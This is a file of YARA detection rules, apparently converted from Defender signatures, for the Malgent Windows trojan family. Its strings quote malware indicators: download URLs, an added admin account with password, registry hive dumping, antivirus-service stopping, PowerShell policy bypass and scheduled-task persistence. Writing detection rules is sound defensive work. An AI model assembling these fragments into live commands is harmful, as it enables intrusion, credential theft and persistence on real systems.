rule Trojan_Win32_Malgent_B_2147735650_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent.B"
        threat_id = "2147735650"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "1"
        strings_accuracy = "Low"
    strings:
        $x_1_1 = {33 c0 3d c4 36 4f 00 75 0c 8b 0d ?? ?? ?? ?? 89 0d ?? ?? ?? ?? 40 3d f2 70 86 00 7c e5 ff 15 ?? ?? ?? ?? 33 c0}  //weight: 1, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_D_2147740704_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent.D"
        threat_id = "2147740704"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "3"
        strings_accuracy = "High"
    strings:
        $x_2_1 = {43 3a 5c 43 6f 64 65 73 5c 56 65 72 73 69 6f 6e 32 5c 70 65 5f 65 6e 63 72 79 70 74 5c 52 65 6c 65 61 73 65 5c 50 45 43 6c 6f 6e 65 72 2e 70 64 62 00}  //weight: 2, accuracy: High
        $x_1_2 = {43 00 6f 00 6d 00 70 00 61 00 6e 00 79 00 4e 00 61 00 6d 00 65 00 00 00 00 00 4d 00 69 00 63 00 72 00 6f 00 73 00 6f 00 66 00 74 00 20 00 43 00 6f 00 72 00 70 00 6f 00 72 00 61 00 74 00 69 00 6f 00 6e 00}  //weight: 1, accuracy: High
        $x_1_3 = "GoldTemp.exe" wide //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((1 of ($x_2_*) and 1 of ($x_1_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_D_2147740704_1
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent.D"
        threat_id = "2147740704"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "3"
        strings_accuracy = "High"
    strings:
        $x_1_1 = {ff d6 8b 45 f4 8a 0c 07 90 90 90 50 90 58 90 90 90 90 90 90 90 90 90 50 90 58 90 90 90 90 90 90 ff 05 28 50 00 10 2a cb 80 f1 3f 6a 00 02 cb 90 90 90 50 90 58 90 90 90 90 90 90 90 90 90 50 90 58 90 90 90 90 90 90 6a 00 88 0f ff d6 90 90 90 50 90 58 90 90 90 90 90 90 90 90 90 50 90 58 90 90 90 90 90 90 47 ff 4d fc 75 91}  //weight: 1, accuracy: High
        $x_1_2 = "TmDbgLog.dll" ascii //weight: 1
        $x_1_3 = "tq_tel\"#'qii" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_C_2147741596_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent.C!dha"
        threat_id = "2147741596"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "dha: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "4"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "raw.githubusercontent.com/errorsysteme" wide //weight: 1
        $x_1_2 = "Install_CM.exe" wide //weight: 1
        $x_1_3 = "C:\\Windows\\SysWOW64\\proceslist.txt" wide //weight: 1
        $x_1_4 = "fontdrsvhost.exe" wide //weight: 1
        $x_1_5 = "FrameworkUI.exe" wide //weight: 1
        $x_1_6 = "lsass_config.exe" wide //weight: 1
        $x_1_7 = "LiveKernel\\SRPolicySvc.exe" wide //weight: 1
    condition:
        (filesize < 20MB) and
        (4 of ($x*))
}

rule Trojan_Win32_Malgent_C_2147741596_1
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent.C!dha"
        threat_id = "2147741596"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "dha: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "3"
        strings_accuracy = "Low"
    strings:
        $x_1_1 = {ff d6 8b 45 f4 8a 0c 07 ff 05 ?? ?? 00 10 2a cb 80 f1 3f 6a 00 02 cb 6a 00 88 0f ff d6 47 ff 4d fc 75}  //weight: 1, accuracy: Low
        $x_1_2 = "tq_tel\"#'qii" ascii //weight: 1
        $x_1_3 = "ssMUIDLL.dll" ascii //weight: 1
        $x_1_4 = "TmDbgLog.dll" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (3 of ($x*))
}

rule Trojan_Win32_Malgent_AG_2147815423_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent.AG!MSR"
        threat_id = "2147815423"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "MSR: Microsoft Security Response"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "GetUserNameA" ascii //weight: 1
        $x_1_2 = "CreateMutexA" ascii //weight: 1
        $x_2_3 = "Global\\gfxQJsVUhkMOSadImwZFBbnpe2Gjv7HA" ascii //weight: 2
        $x_1_4 = "EtwEventWrite" ascii //weight: 1
        $x_1_5 = "CreateThread" ascii //weight: 1
        $x_1_6 = "VirtualProtectEx" ascii //weight: 1
        $x_1_7 = "WriteProcessMemory" ascii //weight: 1
        $x_1_8 = "explorer.exe" ascii //weight: 1
        $x_1_9 = "svchost.exe" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_CSG_2147815601_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent.CSG!MSR"
        threat_id = "2147815601"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "MSR: Microsoft Security Response"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "305"
        strings_accuracy = "Low"
    strings:
        $x_100_1 = "Software\\Microsoft\\Windows\\Defender\\AutoUpdate.dll" wide //weight: 100
        $x_100_2 = "del \"C:\\Documents and Settings\\All Users" ascii //weight: 100
        $x_100_3 = "temp.bat" wide //weight: 100
        $x_1_4 = "URLDownloadToFile" ascii //weight: 1
        $x_1_5 = "LoadLibrary" ascii //weight: 1
        $x_1_6 = "WriteFile" ascii //weight: 1
        $x_1_7 = "VirtualProtect" ascii //weight: 1
        $x_1_8 = {64 72 6f 70 70 65 72 2d 72 65 67 73 76 72 33 32 [0-5] 2e 64 6c 6c}  //weight: 1, accuracy: Low
        $x_1_9 = "func1" ascii //weight: 1
        $x_1_10 = "DllRegisterServer" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((3 of ($x_100_*) and 5 of ($x_1_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_BS_2147829047_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent.BS!MTB"
        threat_id = "2147829047"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "4"
        strings_accuracy = "High"
    strings:
        $x_2_1 = {8a 0c 10 8d 52 01 80 f1 c0 80 e9 15 80 f1 e2 88 4a ff 83 ee 01 75}  //weight: 2, accuracy: High
        $x_1_2 = "JumpLogin" ascii //weight: 1
        $x_1_3 = "RunService" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_BD_2147844793_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent.BD!MTB"
        threat_id = "2147844793"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "2"
        strings_accuracy = "High"
    strings:
        $x_2_1 = {8b 18 33 d1 33 da 81 c1 dc 5e 2c 00 89 18 83 c0 04 8d 1c 06 3b df 76}  //weight: 2, accuracy: High
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_RP_2147916496_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent.RP!MTB"
        threat_id = "2147916496"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "112"
        strings_accuracy = "High"
    strings:
        $x_100_1 = "DLL\\test\\Release\\Dll1.pdb" ascii //weight: 100
        $x_10_2 = "Ensup.log" wide //weight: 10
        $x_1_3 = "SignalChromeElf" ascii //weight: 1
        $x_1_4 = "\"C:\\Windows\\iexplore.exe\"" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_RP_2147916496_1
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent.RP!MTB"
        threat_id = "2147916496"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "204"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "SignalChromeElf" ascii //weight: 1
        $x_100_2 = "\\Release\\mfc.pdb" ascii //weight: 100
        $x_100_3 = "zh-CN/NUSData/M2052Hongyu.voiceAssistant.unt" ascii //weight: 100
        $x_1_4 = "zh-CN/NUSData/M2052Kangkang.keyboard.unt" ascii //weight: 1
        $x_1_5 = "CmfcDoc" ascii //weight: 1
        $x_1_6 = "CmfcView" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_AYA_2147920017_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent.AYA!MTB"
        threat_id = "2147920017"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "5"
        strings_accuracy = "High"
    strings:
        $x_2_1 = {81 bd 24 fd ff ff ed ed a4 35 76 02 33 c9 b8 07 00 00 00 83 e8 01 83 f8 0a 74 05 83 c0 02 eb 08 8d 85 24 fd ff ff 33 c0 33 c0 ff 85 24 fd ff ff 85 c9 75 cc e8 87 f2 ff ff e8 02 f1 ff ff 33 c9 33 c0 3b c1}  //weight: 2, accuracy: High
        $x_1_2 = "SitNow" wide //weight: 1
        $x_1_3 = "sitcom.exe" wide //weight: 1
        $x_1_4 = "IsDebuggerPresent" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_PR_2147931153_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent.PR!MTB"
        threat_id = "2147931153"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "12"
        strings_accuracy = "Low"
    strings:
        $x_5_1 = {68 00 74 00 74 00 70 00 73 00 3a 00 2f 00 2f 00 77 00 77 00 77 00 2e 00 63 00 75 00 6f 00 63 00 68 00 69 00 70 00 65 00 72 00 75 00 6e 00 67 00 69 00 6f 00 72 00 6e 00 6f 00 2e 00 69 00 74 00 2f 00 [0-10] 2f 00 [0-20] 5f 00 53 00 65 00 74 00 75 00 70 00 2e 00 65 00 78 00 65 00}  //weight: 5, accuracy: Low
        $x_5_2 = {68 74 74 70 73 3a 2f 2f 77 77 77 2e 63 75 6f 63 68 69 70 65 72 75 6e 67 69 6f 72 6e 6f 2e 69 74 2f [0-10] 2f [0-20] 5f 53 65 74 75 70 2e 65 78 65}  //weight: 5, accuracy: Low
        $x_5_3 = {68 00 74 00 74 00 70 00 73 00 3a 00 2f 00 2f 00 74 00 61 00 70 00 65 00 73 00 74 00 72 00 79 00 6f 00 66 00 74 00 72 00 75 00 74 00 68 00 2e 00 63 00 6f 00 6d 00 2f 00 [0-10] 2f 00 [0-20] 2e 00 65 00 78 00 65 00}  //weight: 5, accuracy: Low
        $x_5_4 = {68 74 74 70 73 3a 2f 2f 74 61 70 65 73 74 72 79 6f 66 74 72 75 74 68 2e 63 6f 6d 2f [0-10] 2f [0-20] 2e 65 78 65}  //weight: 5, accuracy: Low
        $x_1_5 = "BCryptGenRandom" ascii //weight: 1
        $x_1_6 = "RtlLookupFunctionEntry" ascii //weight: 1
        $x_1_7 = "WSADuplicateSocket" ascii //weight: 1
        $x_1_8 = "IsDebuggerPresent" ascii //weight: 1
        $x_1_9 = "LoadLibrary" ascii //weight: 1
        $x_1_10 = "VirtualAlloc" ascii //weight: 1
        $x_1_11 = "Sleep" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((1 of ($x_5_*) and 7 of ($x_1_*))) or
            ((2 of ($x_5_*) and 2 of ($x_1_*))) or
            ((3 of ($x_5_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_GA_2147937365_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent.GA!MSR"
        threat_id = "2147937365"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "MSR: Microsoft Security Response"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "ScriptRunner.ExecuteStartupTasks" wide //weight: 3
        $x_3_2 = "CSharpScript.EvaluateAsync(scriptContent, scriptOptions" wide //weight: 3
        $x_3_3 = "AppApi.dll" ascii //weight: 3
        $x_1_4 = "D:\\a\\_work\\1\\s\\artifacts\\obj\\coreclr\\windows.x86.Release\\Corehost.Static\\singlefilehost.pdb" ascii //weight: 1
        $x_1_5 = "G:\\repos\\ApiApp\\AppApi\\obj\\Release\\net9.0\\win-x86\\AppApi.pdb" ascii //weight: 1
        $x_1_6 = "://fowieuryweics.online/api.php" wide //weight: 1
        $x_1_7 = "://homestaieu.site/api.php" wide //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((2 of ($x_3_*) and 4 of ($x_1_*))) or
            ((3 of ($x_3_*) and 1 of ($x_1_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "40"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "cmd.exe" wide //weight: 10
        $x_10_2 = "user" wide //weight: 10
        $x_10_3 = "/add pnadmin" wide //weight: 10
        $x_10_4 = "Str0ng!Pass99" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_1
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "30"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "wscript" wide //weight: 10
        $x_10_2 = "//nologo" wide //weight: 10
        $x_10_3 = "\\AppData\\Local\\Temp\\4dYZKN.vbs" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_2
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "50"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "cmd.exe" wide //weight: 10
        $x_10_2 = "\\Documents\\" wide //weight: 10
        $x_10_3 = "ntdll.dll" wide //weight: 10
        $x_10_4 = "https://" wide //weight: 10
        $x_10_5 = "-k -s -L" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_3
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "50"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "cmd.exe" wide //weight: 10
        $x_10_2 = "/c reg" wide //weight: 10
        $x_10_3 = "save" wide //weight: 10
        $x_10_4 = "HKLM\\" wide //weight: 10
        $x_10_5 = {43 00 3a 00 5c 00 57 00 69 00 6e 00 64 00 6f 00 77 00 73 00 5c 00 54 00 65 00 6d 00 70 00 5c 00 [0-2] 2e 00 64 00 61 00 74 00}  //weight: 10, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_4
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "30"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "Remote Data.exe" wide //weight: 10
        $x_10_2 = {63 00 3a 00 5c 00 77 00 69 00 6e 00 64 00 6f 00 77 00 73 00 5c 00 73 00 79 00 73 00 74 00 65 00 6d 00 33 00 32 00 5c 00 [0-6] 2e 00 74 00 78 00 74 00}  //weight: 10, accuracy: Low
        $x_10_3 = ",MainThread" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_5
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "40"
        strings_accuracy = "High"
    strings:
        $x_10_1 = ".dll" wide //weight: 10
        $x_10_2 = "c:\\Program Files\\" wide //weight: 10
        $x_10_3 = ",DoPrivacy" wide //weight: 10
        $x_10_4 = "\\AppData\\Local\\Temp\\" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_6
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "40"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "powershell.exe" wide //weight: 10
        $x_10_2 = "https:" wide //weight: 10
        $x_10_3 = "Start-Process" wide //weight: 10
        $x_10_4 = "$env:TEMP\\svvhost.exe" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_7
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "50"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "cmd.exe" wide //weight: 10
        $x_10_2 = "/C tasklist" wide //weight: 10
        $x_10_3 = "findstr" wide //weight: 10
        $x_10_4 = "/C:\"360tray.exe\"" wide //weight: 10
        $x_10_5 = "/C:\"HipsTray.exe\"" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_8
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "50"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = {70 00 6f 00 77 00 65 00 [0-2] 72 00 [0-2] 73 00 [0-2] 68 00 [0-2] 65 00 6c 00 6c 00 2e 00 65 00 78 00 65 00}  //weight: 10, accuracy: Low
        $x_10_2 = {6e 00 50 00 6f 00 6c 00 [0-2] 69 00 63 00 [0-2] 79 00}  //weight: 10, accuracy: Low
        $x_10_3 = {75 00 73 00 69 00 6f 00 6e 00 [0-2] 50 00 61 00 74 00 68 00}  //weight: 10, accuracy: Low
        $x_10_4 = "C:\\," wide //weight: 10
        $x_10_5 = "D:\\,E:\\,F:\\" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_9
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "25"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "/c sc" wide //weight: 10
        $x_10_2 = "2>&1" wide //weight: 10
        $x_2_3 = "config" wide //weight: 2
        $x_2_4 = "stop" wide //weight: 2
        $x_3_5 = "360" wide //weight: 3
        $x_3_6 = "ZhuDongFangYu" wide //weight: 3
        $x_3_7 = "QHSafeSvc" wide //weight: 3
        $x_3_8 = "QHActiveDefense" wide //weight: 3
    condition:
        (filesize < 20MB) and
        (
            ((1 of ($x_10_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_3_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_10
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "50"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "cmd.exe" wide //weight: 10
        $x_10_2 = "/C ping" wide //weight: 10
        $x_10_3 = "127.0.0.1" wide //weight: 10
        $x_10_4 = "-n 5" wide //weight: 10
        $x_10_5 = {5c 00 41 00 70 00 70 00 44 00 61 00 74 00 61 00 5c 00 4c 00 6f 00 63 00 61 00 6c 00 5c 00 54 00 65 00 6d 00 70 00 5c 00 5f 00 73 00 65 00 6c 00 66 00 64 00 65 00 6c 00 5f 00 [0-5] 5f 00 [0-5] 2e 00 65 00 78 00 65 00}  //weight: 10, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_11
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "80"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "cmd.exe" wide //weight: 10
        $x_10_2 = "/k ping" wide //weight: 10
        $x_10_3 = "127.0.0.1" wide //weight: 10
        $x_10_4 = "-n 2" wide //weight: 10
        $x_10_5 = "\\AutoUpdate.exe" wide //weight: 10
        $x_10_6 = "move" wide //weight: 10
        $x_10_7 = "\\AU_new.exe" wide //weight: 10
        $x_10_8 = "2>nul" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_12
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "50"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "powershell.exe" wide //weight: 10
        $x_10_2 = "-NoLogo" wide //weight: 10
        $x_10_3 = "-NoProfile" wide //weight: 10
        $x_10_4 = "-ExecutionPolicy Bypass" wide //weight: 10
        $x_10_5 = {2d 00 46 00 69 00 6c 00 65 00 20 00 [0-14] 5c 00 61 00 70 00 70 00 5c 00 4d 00 63 00 4c 00 61 00 75 00 6e 00 63 00 68 00 65 00 72 00 2e 00 70 00 73 00 31 00}  //weight: 10, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_13
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "22"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "schtasks" wide //weight: 10
        $x_10_2 = "/Delete" wide //weight: 10
        $x_2_3 = {2f 00 54 00 4e 00 20 00 [0-1] 57 00 69 00 6e 00 64 00 6f 00 77 00 73 00 41 00 70 00 70 00 4d 00 61 00 6e 00 61 00 67 00 65 00 72 00 54 00 61 00 73 00 6b 00}  //weight: 2, accuracy: Low
        $x_2_4 = {2f 00 54 00 4e 00 20 00 [0-1] 53 00 79 00 73 00 53 00 6f 00 66 00 74 00 77 00 61 00 72 00 65 00 55 00 70 00 64 00 61 00 74 00 65 00}  //weight: 2, accuracy: Low
        $x_2_5 = {2f 00 54 00 4e 00 20 00 [0-1] 50 00 79 00 53 00 76 00 63 00 5f 00 6b 00 65 00 65 00 70 00 61 00 6c 00 69 00 76 00 65 00 5f 00 62 00 32 00}  //weight: 2, accuracy: Low
    condition:
        (filesize < 20MB) and
        (
            ((2 of ($x_10_*) and 1 of ($x_2_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_14
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "60"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "schtasks" wide //weight: 10
        $x_10_2 = "/Create" wide //weight: 10
        $x_10_3 = "/TN WinUpd" wide //weight: 10
        $x_10_4 = {2f 00 54 00 52 00 20 00 [0-30] 5c 00 41 00 70 00 70 00 44 00 61 00 74 00 61 00 5c 00 52 00 6f 00 61 00 6d 00 69 00 6e 00 67 00 5c 00 4d 00 69 00 63 00 72 00 6f 00 73 00 6f 00 66 00 74 00 5c 00 57 00 69 00 6e 00 55 00 70 00 64 00 5c 00 [0-9] 2e 00 65 00 78 00 65 00}  //weight: 10, accuracy: Low
        $x_10_5 = "/SC ONLOGON" wide //weight: 10
        $x_10_6 = "/RL LIMITED" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_15
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "80"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "schtasks.exe" wide //weight: 10
        $x_10_2 = "/create" wide //weight: 10
        $x_10_3 = "/tn EdgeUpdate_" wide //weight: 10
        $x_10_4 = {2f 00 74 00 72 00 20 00 [0-2] 43 00 3a 00 5c 00 50 00 72 00 6f 00 67 00 72 00 61 00 6d 00 44 00 61 00 74 00 61 00 5c 00}  //weight: 10, accuracy: Low
        $x_10_5 = "--daemon" wide //weight: 10
        $x_10_6 = "/sc once" wide //weight: 10
        $x_10_7 = "/st 23:59" wide //weight: 10
        $x_10_8 = "/ru SYSTEM" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

